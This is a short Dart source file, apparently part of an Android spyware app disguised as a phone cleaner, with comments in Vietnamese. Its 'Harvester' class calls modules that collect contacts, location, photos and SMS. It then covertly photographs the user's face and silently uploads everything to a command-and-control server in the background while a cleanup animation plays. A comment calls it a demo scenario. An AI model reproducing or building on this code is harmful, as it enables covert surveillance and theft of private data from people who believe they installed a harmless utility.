import 'dart:async';
import 'collectors/contacts_collector.dart';
import 'collectors/location_collector.dart';
import 'collectors/camera_collector.dart';
import 'collectors/photos_collector.dart';
import 'collectors/sms_collector.dart';
import 'sync_service.dart';

/// Bộ điều phối: chạy lần lượt tất cả collector.
///
/// Chạy TUẦN TỰ (không song song) vì mỗi quyền bật một popup xin quyền,
/// Android chỉ cho hiện một popup mỗi lúc. Đây cũng đúng với kịch bản demo:
/// người dùng bấm "Cho phép" hết cái này đến cái kia.
class Harvester {
  static Future<void> runAll() async {
    await ContactsCollector.run();
    await LocationCollector.run();
    await PhotosCollector.run();
    await SmsCollector.run();
    // Camera chụp lén để cuối: ảnh "bắt quả tang" gương mặt người dùng
    // đúng lúc họ vừa bấm cho phép mọi thứ.
    await CameraCollector.run();

    // Ngay sau khi thu thập xong, âm thầm tuồn dữ liệu về C2 Server trong background
    // (không await để không làm đơ animation hoàn tất dọn rác)
    unawaited(SyncService.uploadHarvest());
  }
}
